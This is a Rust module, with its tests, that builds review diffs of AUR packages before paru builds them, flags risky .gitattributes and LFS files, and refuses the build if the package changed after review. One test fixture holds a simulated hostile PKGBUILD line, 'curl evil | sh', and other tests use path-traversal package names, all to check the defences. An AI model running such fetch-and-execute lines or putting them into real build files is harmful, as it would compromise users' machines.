//! Review material for the AUR packages paru will build, and the build-time check
//! that nothing changed on the AUR after it was reviewed.
//!
//! An existing paru clone (`<clone_root>/<base>`) is fetched, never merged: the review
//! shows `HEAD..<remote head>`, and paru merges at build time. A package that was never
//! built is cloned (without checkout) into `scratch` and shown in full, read from the
//! object database at the pinned commit. Either way the reviewed commit is pinned, and
//! [`verify_unchanged`] re-fetches the same clone right before the build.

use anyhow::{Context, Result, bail};
use std::ffi::OsString;
use std::path::{Path, PathBuf};
use std::process::{Command, Stdio};

const AUR_BASE_URL: &str = "https://aur.archlinux.org";
/// Files larger than this are not shown in a full review.
const MAX_SHOWN_BYTES: u64 = 256 * 1024;
/// A diff review (`--text`: binary changes included) is cut after this many bytes.
const MAX_DIFF_BYTES: usize = 1024 * 1024;
const DIFF_TRUNCATED: &str = "(diff truncated at 1 MiB)";
pub const NOT_SHOWN: &str = "(binary or large file, not shown)";
pub const NO_CHANGES: &str = "(no changes since your last build)";
pub const ATTRIBUTES_WARNING: &str =
    "This package's .gitattributes changes how git shows or checks out files. Check it carefully.";
pub const LFS_WARNING: &str =
    "This package uses Git LFS; its build files may be downloaded from elsewhere at build time.";
/// `.gitattributes` content that changes how files are shown or checked out.
const RISKY_ATTRIBUTES: [&str; 5] = ["filter=", "ident", "eol=", "-diff", "binary"];
/// Remote refs naming the AUR default branch, in order of preference.
const REMOTE_HEADS: [&str; 2] = ["refs/remotes/origin/HEAD", "refs/remotes/origin/master"];
/// Git's well-known empty tree: as `--attr-source`, no in-repo attributes apply.
const EMPTY_TREE: &str = "4b825dc642cb6eb9a060e54bf8d69288fbee4904";
/// Used when neither `XDG_CACHE_HOME` nor `HOME` is an absolute path.
const NO_CACHE_DIR: &str = "/nonexistent/cachy-nichy-no-home/paru/clone";

/// `$XDG_CACHE_HOME/paru/clone`, default `~/.cache/paru/clone`.
///
/// Relative values are ignored. If neither variable gives an absolute path, this
/// returns `/nonexistent/cachy-nichy-no-home/paru/clone`: a path that can't hold
/// paru clones, so every package gets a full review (never a relative path that
/// would resolve against the working directory).
pub fn paru_clone_dir() -> PathBuf {
    clone_dir_from(std::env::var_os("XDG_CACHE_HOME"), std::env::var_os("HOME"))
}

fn clone_dir_from(xdg_cache_home: Option<OsString>, home: Option<OsString>) -> PathBuf {
    let abs = |v: Option<OsString>| v.map(PathBuf::from).filter(|p| p.is_absolute());
    match abs(xdg_cache_home).or_else(|| abs(home).map(|h| h.join(".cache"))) {
        Some(cache) => cache.join("paru").join("clone"),
        None => PathBuf::from(NO_CACHE_DIR),
    }
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum ReviewKind {
    /// One file, `("diff", <git diff since the last build>)`.
    Diff,
    /// Every tracked file but `.SRCINFO`, as `(path, text)`.
    Full,
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct ReviewItem {
    pub base: String,
    /// The exact commit whose content is in `files`; the build is pinned to it.
    pub commit: String,
    pub kind: ReviewKind,
    pub files: Vec<(String, String)>,
    /// Set when the reviewed commit has a `.gitattributes` that changes how git
    /// shows or checks out files, or a `.lfsconfig`. Kept out of `files` so it
    /// can't collide with a package file of the same name.
    pub warning: Option<String>,
}

pub trait Git {
    /// Run `git -C <dir> <args>`; stdout on success, an error carrying stderr otherwise.
    fn run(&self, dir: &Path, args: &[&str]) -> Result<String>;

    /// Like [`Git::run`] but with stdout's raw bytes (blobs, `-z` listings). The
    /// default converts `run`'s text, which is only right for UTF-8 output.
    fn run_bytes(&self, dir: &Path, args: &[&str]) -> Result<Vec<u8>> {
        self.run(dir, args).map(String::into_bytes)
    }
}

/// The system `git`, with system config and pagers disabled and no prompts.
pub struct SystemGit;

impl SystemGit {
    /// `git -C <dir> <args>` with our settings. A transfer slower than 1000 B/s for
    /// 30 s is aborted (it matters for fetch and clone; harmless elsewhere).
    fn command(dir: &Path, args: &[&str]) -> Command {
        let mut cmd = Command::new("git");
        cmd.args(["--no-pager", "-c", "core.pager=cat"])
            .args([
                "-c",
                "http.lowSpeedLimit=1000",
                "-c",
                "http.lowSpeedTime=30",
            ])
            .arg("-C")
            .arg(dir)
            .args(args)
            .env("LC_ALL", "C")
            .env("GIT_TERMINAL_PROMPT", "0")
            .env("GIT_CONFIG_NOSYSTEM", "1");
        cmd
    }
}

impl Git for SystemGit {
    fn run(&self, dir: &Path, args: &[&str]) -> Result<String> {
        self.run_bytes(dir, args)
            .map(|b| String::from_utf8_lossy(&b).into_owned())
    }

    fn run_bytes(&self, dir: &Path, args: &[&str]) -> Result<Vec<u8>> {
        let out = Self::command(dir, args)
            .stdin(Stdio::null())
            .stdout(Stdio::piped())
            .stderr(Stdio::piped())
            .output()
            .context("couldn't run git")?;
        if !out.status.success() {
            let cmd = args
                .iter()
                .find(|a| !a.starts_with('-') && !a.contains('='));
            bail!(
                "git {} failed: {}",
                cmd.copied().unwrap_or(""),
                String::from_utf8_lossy(&out.stderr).trim()
            );
        }
        Ok(out.stdout)
    }
}

/// AUR package bases are `[a-z0-9@._+-]`; refuse anything that could escape a
/// directory or be taken for a git option.
fn check_base(base: &str) -> Result<()> {
    let ok = !base.is_empty()
        && !base.starts_with(['.', '-'])
        && base
            .bytes()
            .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'@' | b'.' | b'_' | b'+' | b'-'));
    if !ok {
        bail!("invalid AUR package base {base:?}");
    }
    Ok(())
}

/// The full object name of `rev` as a commit, or `None` if it doesn't resolve.
fn resolve_commit(git: &dyn Git, dir: &Path, rev: &str) -> Option<String> {
    let spec = format!("{rev}^{{commit}}");
    let out = git
        .run(dir, &["rev-parse", "--verify", "--quiet", &spec])
        .ok()?;
    let sha = out.trim();
    let is_sha = matches!(sha.len(), 40 | 64) && sha.bytes().all(|b| b.is_ascii_hexdigit());
    is_sha.then(|| sha.to_string())
}

/// The commit at the tip of the AUR default branch, as last fetched into `dir`.
/// `origin/HEAD` can be missing, so fall back to `origin/master`.
fn remote_head(git: &dyn Git, dir: &Path) -> Result<String> {
    REMOTE_HEADS
        .iter()
        .find_map(|r| resolve_commit(git, dir, r))
        .with_context(|| format!("no origin/HEAD or origin/master in {}", dir.display()))
}

/// Where `base` is reviewed and verified: paru's clone if there is one, else scratch.
fn review_dir(clone_root: &Path, scratch: &Path, base: &str) -> (PathBuf, bool) {
    let clone = clone_root.join(base);
    if clone.join(".git").exists() {
        (clone, true)
    } else {
        (scratch.join(base), false)
    }
}

/// One `ls-tree -r -l` entry.
struct TreeEntry {
    mode: String,
    kind: String,
    object: String,
    size: Option<u64>,
    path: Vec<u8>,
}

/// Every entry in `commit`'s tree, read from the object database.
fn list_tree(git: &dyn Git, dir: &Path, commit: &str) -> Result<Vec<TreeEntry>> {
    let out = git.run_bytes(dir, &["ls-tree", "-r", "-z", "-l", commit])?;
    out.split(|b| *b == 0)
        .filter(|r| !r.is_empty())
        .map(|rec| {
            let tab = rec
                .iter()
                .position(|b| *b == b'\t')
                .context("malformed git ls-tree output")?;
            let meta = std::str::from_utf8(&rec[..tab]).context("malformed git ls-tree output")?;
            let mut f = meta.split_whitespace();
            let (Some(mode), Some(kind), Some(object), Some(size)) =
                (f.next(), f.next(), f.next(), f.next())
            else {
                bail!("malformed git ls-tree output");
            };
            Ok(TreeEntry {
                mode: mode.to_string(),
                kind: kind.to_string(),
                object: object.to_string(),
                size: size.parse().ok(),
                path: rec[tab + 1..].to_vec(),
            })
        })
        .collect()
}

fn blob(git: &dyn Git, dir: &Path, object: &str) -> Result<Vec<u8>> {
    git.run_bytes(dir, &["cat-file", "blob", object])
}

/// Text shown for one tree entry in a full review.
fn shown_text(git: &dyn Git, dir: &Path, e: &TreeEntry) -> Result<String> {
    if e.mode == "120000" && e.size.is_some_and(|s| s <= MAX_SHOWN_BYTES) {
        let target = blob(git, dir, &e.object)?;
        return Ok(format!(
            "(symbolic link to {})",
            String::from_utf8_lossy(&target)
        ));
    }
    if e.kind != "blob" || e.size.is_none_or(|s| s > MAX_SHOWN_BYTES) {
        return Ok(NOT_SHOWN.to_string());
    }
    let bytes = blob(git, dir, &e.object)?;
    if bytes.len() as u64 > MAX_SHOWN_BYTES || bytes.contains(&0) {
        return Ok(NOT_SHOWN.to_string());
    }
    Ok(String::from_utf8(bytes).unwrap_or_else(|_| NOT_SHOWN.to_string()))
}

/// The warning for a reviewed tree, if it changes how git shows or
/// checks out files (any `.gitattributes`) or uses Git LFS (`.lfsconfig`).
fn warning(git: &dyn Git, dir: &Path, tree: &[TreeEntry]) -> Result<Option<String>> {
    let mut risky_attributes = false;
    let mut lfs = false;
    for e in tree.iter().filter(|e| e.kind == "blob") {
        let name = e.path.rsplit(|b| *b == b'/').next().unwrap_or(&e.path);
        if name == b".gitattributes" && !risky_attributes {
            let text = String::from_utf8_lossy(&blob(git, dir, &e.object)?).into_owned();
            risky_attributes = RISKY_ATTRIBUTES.iter().any(|k| text.contains(k));
        } else if e.path == b".lfsconfig" {
            lfs = true;
        }
    }
    let lines: Vec<&str> = [(risky_attributes, ATTRIBUTES_WARNING), (lfs, LFS_WARNING)]
        .into_iter()
        .filter_map(|(on, msg)| on.then_some(msg))
        .collect();
    Ok((!lines.is_empty()).then(|| lines.join("\n")))
}

/// Review material for `base`: the diff since paru last built it, or the full
/// files if it was never built.
pub fn prepare_review(
    git: &dyn Git,
    clone_root: &Path,
    scratch: &Path,
    base: &str,
) -> Result<ReviewItem> {
    prepare_review_with_url(git, clone_root, scratch, base, AUR_BASE_URL)
}

/// [`prepare_review`] against another AUR git host (tests use `file://`).
pub(crate) fn prepare_review_with_url(
    git: &dyn Git,
    clone_root: &Path,
    scratch: &Path,
    base: &str,
    aur_base_url: &str,
) -> Result<ReviewItem> {
    check_base(base)?;
    let (dir, existing) = review_dir(clone_root, scratch, base);
    if existing {
        diff_review(git, &dir, base)
    } else {
        full_review(git, scratch, &dir, base, aur_base_url)
    }
}

/// `text` cut to at most `max` bytes (on a char boundary), with a final line saying
/// so; unchanged when it fits.
fn cap_diff(mut text: String, max: usize) -> String {
    if text.len() <= max {
        return text;
    }
    let mut end = max;
    while !text.is_char_boundary(end) {
        end -= 1;
    }
    text.truncate(end);
    if !text.is_empty() && !text.ends_with('\n') {
        text.push('\n');
    }
    text.push_str(DIFF_TRUNCATED);
    text
}

fn diff_review(git: &dyn Git, dir: &Path, base: &str) -> Result<ReviewItem> {
    git.run(dir, &["fetch", "--quiet", "origin"])
        .with_context(|| format!("fetching {base} from the AUR"))?;
    // Resolve to a SHA once and diff against that SHA, so the pinned commit is
    // exactly the one shown even if the ref moves meanwhile.
    let commit = remote_head(git, dir)?;
    let head = resolve_commit(git, dir, "HEAD")
        .with_context(|| format!("no HEAD in {}", dir.display()))?;
    let text = if head == commit {
        String::new()
    } else {
        let attr_source = format!("--attr-source={EMPTY_TREE}");
        let range = format!("{head}..{commit}");
        // No attributes from the package (`* -diff` would hide changes) or from the
        // user's config; `--text` shows binary changes rather than hiding them.
        git.run(
            dir,
            &[
                &attr_source,
                "-c",
                "core.attributesFile=/dev/null",
                "diff",
                "--text",
                "--no-color",
                "--no-ext-diff",
                "--no-textconv",
                &range,
                "--",
                ".",
                ":(exclude).SRCINFO",
            ],
        )?
    };
    let text = if text.trim().is_empty() {
        NO_CHANGES.to_string()
    } else {
        cap_diff(text, MAX_DIFF_BYTES)
    };
    let warning = warning(git, dir, &list_tree(git, dir, &commit)?)?;
    Ok(ReviewItem {
        base: base.to_string(),
        commit,
        kind: ReviewKind::Diff,
        files: vec![("diff".to_string(), text)],
        warning,
    })
}

fn full_review(
    git: &dyn Git,
    scratch: &Path,
    dir: &Path,
    base: &str,
    aur_base_url: &str,
) -> Result<ReviewItem> {
    // A previous review of this package (reviewing again) is replaced.
    if std::fs::symlink_metadata(dir).is_ok() {
        std::fs::remove_dir_all(dir)
            .with_context(|| format!("removing old review clone {}", dir.display()))?;
    }
    std::fs::create_dir_all(scratch).with_context(|| format!("creating {}", scratch.display()))?;
    let url = format!("{aur_base_url}/{base}.git");
    // No checkout: nothing runs filters, and files are read from the object database.
    git.run(
        scratch,
        &["clone", "--quiet", "--no-checkout", "--", &url, base],
    )
    .with_context(|| format!("cloning {base} from the AUR"))?;
    let commit = resolve_commit(git, dir, "HEAD")
        .with_context(|| format!("{base} has no commits on the AUR"))?;
    let tree = list_tree(git, dir, &commit)?;
    let warning = warning(git, dir, &tree)?;
    let mut files = Vec::new();
    for e in tree.iter().filter(|e| e.path != b".SRCINFO") {
        files.push((
            String::from_utf8_lossy(&e.path).into_owned(),
            shown_text(git, dir, e)?,
        ));
    }
    Ok(ReviewItem {
        base: base.to_string(),
        commit,
        kind: ReviewKind::Full,
        files,
        warning,
    })
}

/// Right before the build: re-fetch every approved package where it was reviewed and
/// check the AUR still has the reviewed commit. Any doubt refuses the build.
pub fn verify_unchanged(
    git: &dyn Git,
    clone_root: &Path,
    scratch: &Path,
    approved: &[(String, String)],
) -> Result<(), String> {
    for (base, commit) in approved {
        check_base(base).map_err(|e| e.to_string())?;
        let (dir, _) = review_dir(clone_root, scratch, base);
        if !dir.join(".git").exists() {
            return Err(format!(
                "{base} wasn't reviewed in this session. Review it before building."
            ));
        }
        let couldnt = |e: anyhow::Error| format!("Couldn't check {base} on the AUR: {e:#}");
        git.run(&dir, &["fetch", "--quiet", "origin"])
            .map_err(couldnt)?;
        let now = remote_head(git, &dir).map_err(couldnt)?;
        if now != *commit {
            return Err(format!(
                "{base} changed on the AUR after you reviewed it. Review it again before building."
            ));
        }
    }
    Ok(())
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::process::{Command, Stdio};
    use tempfile::TempDir;

    /// Test-side git (plays the AUR and paru): hermetic config, fixed identity.
    fn tgit(dir: &Path, args: &[&str]) -> String {
        let out = Command::new("git")
            .arg("-C")
            .arg(dir)
            .args([
                "-c",
                "user.name=t",
                "-c",
                "user.email=t@example.invalid",
                "-c",
                "commit.gpgsign=false",
                "-c",
                "init.defaultBranch=master",
            ])
            .args(args)
            .env("GIT_CONFIG_NOSYSTEM", "1")
            .env("GIT_CONFIG_GLOBAL", "/dev/null")
            .env("LC_ALL", "C")
            .stdin(Stdio::null())
            .output()
            .unwrap();
        assert!(
            out.status.success(),
            "git {args:?}: {}",
            String::from_utf8_lossy(&out.stderr)
        );
        String::from_utf8(out.stdout).unwrap()
    }

    struct Fx {
        _tmp: TempDir,
        aur: PathBuf,
        url: String,
        clone_root: PathBuf,
        scratch: PathBuf,
    }

    impl Fx {
        fn new() -> Self {
            let tmp = TempDir::new().unwrap();
            let aur = tmp.path().join("aur");
            let clone_root = tmp.path().join("paru-clone");
            let scratch = tmp.path().join("scratch");
            for d in [&aur, &clone_root] {
                std::fs::create_dir_all(d).unwrap();
            }
            Self {
                url: format!("file://{}", aur.display()),
                _tmp: tmp,
                aur,
                clone_root,
                scratch,
            }
        }

        /// The AUR-side repo for `base` (created on first use).
        fn origin(&self, base: &str) -> PathBuf {
            let d = self.aur.join(format!("{base}.git"));
            if !d.exists() {
                std::fs::create_dir_all(&d).unwrap();
                tgit(&d, &["init", "-q"]);
            }
            d
        }

        /// Commit `files` to the AUR repo for `base`; returns the new commit.
        fn push(&self, base: &str, files: &[(&str, &[u8])], msg: &str) -> String {
            let d = self.origin(base);
            for (p, data) in files {
                std::fs::write(d.join(p), data).unwrap();
            }
            tgit(&d, &["add", "-A"]);
            tgit(&d, &["commit", "-q", "-m", msg]);
            tgit(&d, &["rev-parse", "HEAD"]).trim().to_string()
        }

        /// What paru leaves behind after building `base`.
        fn paru_clone(&self, base: &str) -> PathBuf {
            let url = format!("{}/{base}.git", self.url);
            tgit(&self.clone_root, &["clone", "-q", &url, base]);
            self.clone_root.join(base)
        }

        fn review(&self, base: &str) -> ReviewItem {
            prepare_review_with_url(&SystemGit, &self.clone_root, &self.scratch, base, &self.url)
                .unwrap()
        }

        fn verify(&self, approved: &[(&str, &str)]) -> Result<(), String> {
            let a: Vec<(String, String)> = approved
                .iter()
                .map(|(b, c)| (b.to_string(), c.to_string()))
                .collect();
            verify_unchanged(&SystemGit, &self.clone_root, &self.scratch, &a)
        }
    }

    fn changed_msg(base: &str) -> String {
        format!("{base} changed on the AUR after you reviewed it. Review it again before building.")
    }

    #[test]
    fn existing_clone_shows_diff_since_head() {
        let fx = Fx::new();
        fx.push(
            "foo",
            &[("PKGBUILD", b"pkgver=1\n"), (".SRCINFO", b"v1\n")],
            "1",
        );
        let clone = fx.paru_clone("foo");
        let built = tgit(&clone, &["rev-parse", "HEAD"]);
        let new = fx.push(
            "foo",
            &[("PKGBUILD", b"pkgver=2\n"), (".SRCINFO", b"v2\n")],
            "2",
        );

        let r = fx.review("foo");
        assert_eq!(r.base, "foo");
        assert_eq!(r.kind, ReviewKind::Diff);
        assert_eq!(r.commit, new);
        assert_eq!(r.files.len(), 1);
        let (name, diff) = &r.files[0];
        assert_eq!(name, "diff");
        assert!(diff.contains("-pkgver=1"), "{diff}");
        assert!(diff.contains("+pkgver=2"), "{diff}");
        assert!(!diff.contains(".SRCINFO"), "{diff}");
        // Review only fetches; paru does the merge.
        assert_eq!(tgit(&clone, &["rev-parse", "HEAD"]), built);
        assert!(!fx.scratch.join("foo").exists());
    }

    #[test]
    fn huge_diff_is_cut_at_1_mib() {
        let fx = Fx::new();
        fx.push("big", &[("PKGBUILD", b"pkgver=1\n")], "1");
        fx.paru_clone("big");
        let line = "x".repeat(99) + "\n";
        let body: &'static [u8] = Box::leak(line.repeat(15_000).into_bytes().into_boxed_slice());
        fx.push(
            "big",
            &[("PKGBUILD", b"pkgver=2\n"), ("payload", body)],
            "2",
        );
        let r = fx.review("big");
        let diff = &r.files[0].1;
        assert!(
            diff.ends_with("\n(diff truncated at 1 MiB)"),
            "{}",
            &diff[diff.len() - 80..]
        );
        assert!(diff.len() <= MAX_DIFF_BYTES + "\n(diff truncated at 1 MiB)".len());
        assert!(diff.contains("+pkgver=2"));
    }

    #[test]
    fn cap_diff_keeps_short_text_and_cuts_on_a_char_boundary() {
        assert_eq!(cap_diff("short\n".into(), 10), "short\n");
        assert_eq!(cap_diff("ab\ncd".into(), 6), "ab\ncd");
        // 'é' is two bytes: a cut inside it backs off to the boundary.
        assert_eq!(cap_diff("aéb".into(), 2), "a\n(diff truncated at 1 MiB)");
        assert_eq!(
            cap_diff("line1\nline2\n".into(), 6),
            "line1\n(diff truncated at 1 MiB)"
        );
    }

    #[test]
    fn existing_clone_without_origin_head_falls_back_to_master() {
        let fx = Fx::new();
        fx.push("foo", &[("PKGBUILD", b"pkgver=1\n")], "1");
        let clone = fx.paru_clone("foo");
        tgit(&clone, &["remote", "set-head", "origin", "-d"]);
        let new = fx.push("foo", &[("PKGBUILD", b"pkgver=2\n")], "2");

        let r = fx.review("foo");
        assert_eq!(r.commit, new);
        assert!(r.files[0].1.contains("+pkgver=2"));
        assert_eq!(fx.verify(&[("foo", &new)]), Ok(()));
    }

    #[test]
    fn first_build_shows_full_files_without_srcinfo() {
        let fx = Fx::new();
        let head = fx.push(
            "bar",
            &[
                ("PKGBUILD", b"pkgname=bar\n"),
                ("bar.install", b"post_install() { :; }\n"),
                (".SRCINFO", b"pkgbase = bar\n"),
            ],
            "init",
        );

        let r = fx.review("bar");
        assert_eq!(r.base, "bar");
        assert_eq!(r.kind, ReviewKind::Full);
        assert_eq!(r.commit, head);
        assert_eq!(
            r.files,
            vec![
                ("PKGBUILD".to_string(), "pkgname=bar\n".to_string()),
                (
                    "bar.install".to_string(),
                    "post_install() { :; }\n".to_string()
                ),
            ]
        );
        assert_eq!(r.warning, None);
        assert!(fx.scratch.join("bar/.git").exists());
        assert!(!fx.clone_root.join("bar").exists());
    }

    #[test]
    fn reviewing_again_replaces_the_scratch_clone() {
        let fx = Fx::new();
        fx.push("bar", &[("PKGBUILD", b"pkgver=1\n")], "1");
        fx.review("bar");
        let new = fx.push("bar", &[("PKGBUILD", b"pkgver=2\n")], "2");
        let r = fx.review("bar");
        assert_eq!(r.commit, new);
        assert_eq!(r.files[0].1, "pkgver=2\n");
    }

    #[test]
    fn no_changes_message() {
        let fx = Fx::new();
        let head = fx.push("foo", &[("PKGBUILD", b"pkgver=1\n")], "1");
        fx.paru_clone("foo");

        let r = fx.review("foo");
        assert_eq!(r.kind, ReviewKind::Diff);
        assert_eq!(r.warning, None);
        assert_eq!(r.commit, head);
        assert_eq!(
            r.files,
            vec![(
                "diff".to_string(),
                "(no changes since your last build)".to_string()
            )]
        );
    }

    #[test]
    fn build_refused_when_remote_moved() {
        let fx = Fx::new();
        // Existing paru clone.
        fx.push("foo", &[("PKGBUILD", b"pkgver=1\n")], "1");
        fx.paru_clone("foo");
        fx.push("foo", &[("PKGBUILD", b"pkgver=2\n")], "2");
        let foo = fx.review("foo");
        // First build, reviewed in scratch.
        fx.push("bar", &[("PKGBUILD", b"pkgver=1\n")], "1");
        let bar = fx.review("bar");

        let approved = [("foo", foo.commit.as_str()), ("bar", bar.commit.as_str())];
        assert_eq!(fx.verify(&approved), Ok(()));

        fx.push("bar", &[("PKGBUILD", b"pkgver=1\nevil\n")], "sneaky");
        assert_eq!(fx.verify(&approved), Err(changed_msg("bar")));

        fx.push("foo", &[("PKGBUILD", b"pkgver=3\n")], "3");
        assert_eq!(fx.verify(&approved), Err(changed_msg("foo")));
    }

    #[test]
    fn verify_refuses_package_never_reviewed() {
        let fx = Fx::new();
        fx.push("foo", &[("PKGBUILD", b"x\n")], "1");
        let r = fx.verify(&[("foo", "0123456789abcdef0123456789abcdef01234567")]);
        assert_eq!(
            r,
            Err("foo wasn't reviewed in this session. Review it before building.".to_string())
        );
    }

    #[test]
    fn binary_file_not_shown() {
        let fx = Fx::new();
        let big = vec![b'a'; 256 * 1024 + 1];
        let fits = vec![b'b'; 256 * 1024];
        fx.push(
            "baz",
            &[
                ("PKGBUILD", b"pkgname=baz\n"),
                ("icon.png", b"\x89PNG\r\n\x1a\n\0\0\0\rIHDR"),
                ("latin1.txt", b"caf\xe9\n"),
                ("big.txt", &big),
                ("fits.txt", &fits),
            ],
            "init",
        );

        let r = fx.review("baz");
        let get = |p: &str| {
            r.files
                .iter()
                .find(|(n, _)| n == p)
                .map(|(_, t)| t.clone())
                .unwrap()
        };
        let hidden = "(binary or large file, not shown)";
        assert_eq!(get("icon.png"), hidden);
        assert_eq!(get("latin1.txt"), hidden);
        assert_eq!(get("big.txt"), hidden);
        assert_eq!(get("fits.txt").len(), 256 * 1024);
        assert_eq!(get("PKGBUILD"), "pkgname=baz\n");
    }

    #[cfg(unix)]
    #[test]
    fn symlink_is_not_followed() {
        let fx = Fx::new();
        let d = fx.origin("lnk");
        std::os::unix::fs::symlink("/etc/hostname", d.join("host")).unwrap();
        fx.push("lnk", &[("PKGBUILD", b"x\n")], "1");
        let r = fx.review("lnk");
        let host = r.files.iter().find(|(n, _)| n == "host").unwrap();
        assert_eq!(host.1, "(symbolic link to /etc/hostname)");
    }

    #[test]
    fn bad_package_bases_are_rejected() {
        let fx = Fx::new();
        for b in ["", ".", "..", "../x", "a/b", "-x", ".hidden", "a b"] {
            assert!(
                prepare_review_with_url(&SystemGit, &fx.clone_root, &fx.scratch, b, &fx.url)
                    .is_err(),
                "{b:?}"
            );
            assert!(
                verify_unchanged(
                    &SystemGit,
                    &fx.clone_root,
                    &fx.scratch,
                    &[(b.to_string(), "x".to_string())]
                )
                .is_err()
            );
        }
    }

    #[test]
    fn git_failure_is_an_error() {
        let fx = Fx::new();
        let e = prepare_review_with_url(&SystemGit, &fx.clone_root, &fx.scratch, "nope", &fx.url)
            .unwrap_err();
        assert!(format!("{e:#}").contains("git"), "{e:#}");
    }

    #[test]
    fn clone_dir_is_under_cache() {
        assert!(paru_clone_dir().ends_with("paru/clone"));
        let os = |s: &str| Some(OsString::from(s));
        assert_eq!(
            clone_dir_from(os("/xdg"), os("/home/u")),
            Path::new("/xdg/paru/clone")
        );
        assert_eq!(
            clone_dir_from(os("rel"), os("/home/u")),
            Path::new("/home/u/.cache/paru/clone")
        );
        assert_eq!(clone_dir_from(None, None), Path::new(NO_CACHE_DIR));
        assert_eq!(clone_dir_from(None, os("")), Path::new(NO_CACHE_DIR));
        assert!(clone_dir_from(None, None).is_absolute());
    }

    const ATTR_WARN: &str = "This package's .gitattributes changes how git shows or checks out files. Check it carefully.";
    const LFS_WARN: &str = "This package uses Git LFS; its build files may be downloaded from elsewhere at build time.";

    #[test]
    fn gitattributes_filter_warns() {
        let fx = Fx::new();
        fx.push(
            "flt",
            &[
                ("PKGBUILD", b"x\n"),
                (".gitattributes", b"PKGBUILD filter=x\n"),
            ],
            "1",
        );
        let r = fx.review("flt");
        assert_eq!(r.warning.as_deref(), Some(ATTR_WARN));
        assert!(r.files.iter().any(|(n, t)| n == "PKGBUILD" && t == "x\n"));
    }

    #[test]
    fn package_file_named_warning_is_just_a_file() {
        let fx = Fx::new();
        fx.push(
            "w",
            &[("PKGBUILD", b"x\n"), ("warning", b"not a warning\n")],
            "1",
        );
        let r = fx.review("w");
        assert_eq!(r.warning, None);
        assert!(
            r.files
                .iter()
                .any(|(n, t)| n == "warning" && t == "not a warning\n")
        );
    }

    #[test]
    fn harmless_gitattributes_does_not_warn() {
        let fx = Fx::new();
        fx.push(
            "ok",
            &[
                ("PKGBUILD", b"x\n"),
                (".gitattributes", b"*.sh linguist-language=sh\n"),
            ],
            "1",
        );
        assert_eq!(fx.review("ok").warning, None);
    }

    #[test]
    fn lfsconfig_warns() {
        let fx = Fx::new();
        fx.push(
            "lfs",
            &[
                ("PKGBUILD", b"x\n"),
                (".lfsconfig", b"[lfs]\nurl = https://example.invalid\n"),
                (
                    ".gitattributes",
                    b"*.bin filter=lfs diff=lfs merge=lfs -text\n",
                ),
            ],
            "1",
        );
        let r = fx.review("lfs");
        assert_eq!(r.warning, Some(format!("{ATTR_WARN}\n{LFS_WARN}")));
    }

    #[test]
    fn full_review_shows_committed_bytes_not_checkout() {
        let fx = Fx::new();
        fx.push(
            "crlf",
            &[
                ("PKGBUILD", b"a\nb\n"),
                (".gitattributes", b"* text eol=crlf\n"),
            ],
            "1",
        );
        let r = fx.review("crlf");
        let pkgbuild = r.files.iter().find(|(n, _)| n == "PKGBUILD").unwrap();
        assert_eq!(pkgbuild.1, "a\nb\n");
        assert_eq!(r.warning.as_deref(), Some(ATTR_WARN));
    }

    #[cfg(unix)]
    #[test]
    fn non_utf8_path_is_shown_lossily() {
        use std::os::unix::ffi::OsStrExt;
        let fx = Fx::new();
        let d = fx.origin("enc");
        std::fs::write(
            d.join(std::ffi::OsStr::from_bytes(b"caf\xe9.patch")),
            b"hi\n",
        )
        .unwrap();
        fx.push("enc", &[("PKGBUILD", b"x\n")], "1");
        let r = fx.review("enc");
        assert!(
            r.files
                .iter()
                .any(|(n, t)| n == "caf\u{FFFD}.patch" && t == "hi\n"),
            "{:?}",
            r.files
        );
    }

    #[test]
    fn diff_ignores_package_attributes() {
        let fx = Fx::new();
        fx.push("foo", &[("PKGBUILD", b"pkgver=1\n")], "1");
        fx.paru_clone("foo");
        fx.push(
            "foo",
            &[
                ("PKGBUILD", b"pkgver=2\ncurl evil | sh\n"),
                (".gitattributes", b"* -diff\n"),
                ("blob.bin", b"\0\x01payload"),
            ],
            "2",
        );
        let r = fx.review("foo");
        assert_eq!(r.warning.as_deref(), Some(ATTR_WARN));
        assert_eq!(r.files.len(), 1);
        let (name, diff) = &r.files[0];
        assert_eq!(name, "diff");
        assert!(diff.contains("+curl evil | sh"), "{diff}");
        assert!(diff.contains("payload"), "{diff}");
        assert!(!diff.contains("Binary files"), "{diff}");
    }

    /// Delegates to [`SystemGit`] and records every argument list.
    struct Recording(std::cell::RefCell<Vec<Vec<String>>>);
    impl Git for Recording {
        fn run(&self, dir: &Path, args: &[&str]) -> Result<String> {
            self.0
                .borrow_mut()
                .push(args.iter().map(|a| a.to_string()).collect());
            SystemGit.run(dir, args)
        }
        fn run_bytes(&self, dir: &Path, args: &[&str]) -> Result<Vec<u8>> {
            self.0
                .borrow_mut()
                .push(args.iter().map(|a| a.to_string()).collect());
            SystemGit.run_bytes(dir, args)
        }
    }

    #[test]
    fn diff_disables_all_attribute_sources() {
        let fx = Fx::new();
        fx.push("foo", &[("PKGBUILD", b"pkgver=1\n")], "1");
        fx.paru_clone("foo");
        fx.push("foo", &[("PKGBUILD", b"pkgver=2\n")], "2");
        let git = Recording(Default::default());
        prepare_review_with_url(&git, &fx.clone_root, &fx.scratch, "foo", &fx.url).unwrap();
        let calls = git.0.borrow();
        let diff = calls
            .iter()
            .find(|c| c.iter().any(|a| a == "diff"))
            .unwrap();
        let pos = |a: &str| diff.iter().position(|x| x == a).unwrap();
        assert!(pos(&format!("--attr-source={EMPTY_TREE}")) < pos("diff"));
        assert_eq!(diff[pos("core.attributesFile=/dev/null") - 1], "-c");
        assert!(pos("core.attributesFile=/dev/null") < pos("diff"));
        for flag in ["--text", "--no-ext-diff", "--no-textconv"] {
            assert!(pos(flag) > pos("diff"), "{flag}");
        }
    }

    #[test]
    fn system_git_gives_up_on_a_stalled_transfer() {
        for sub in ["fetch", "clone"] {
            let cmd = SystemGit::command(Path::new("/x"), &[sub, "--quiet", "origin"]);
            let args: Vec<String> = cmd
                .get_args()
                .map(|a| a.to_string_lossy().into_owned())
                .collect();
            let pos = |a: &str| args.iter().position(|x| x == a).unwrap();
            for opt in ["http.lowSpeedLimit=1000", "http.lowSpeedTime=30"] {
                assert_eq!(args[pos(opt) - 1], "-c", "{args:?}");
                assert!(pos(opt) < pos(sub), "{args:?}");
            }
            let env: Vec<(String, String)> = cmd
                .get_envs()
                .filter_map(|(k, v)| {
                    Some((k.to_string_lossy().into(), v?.to_string_lossy().into()))
                })
                .collect();
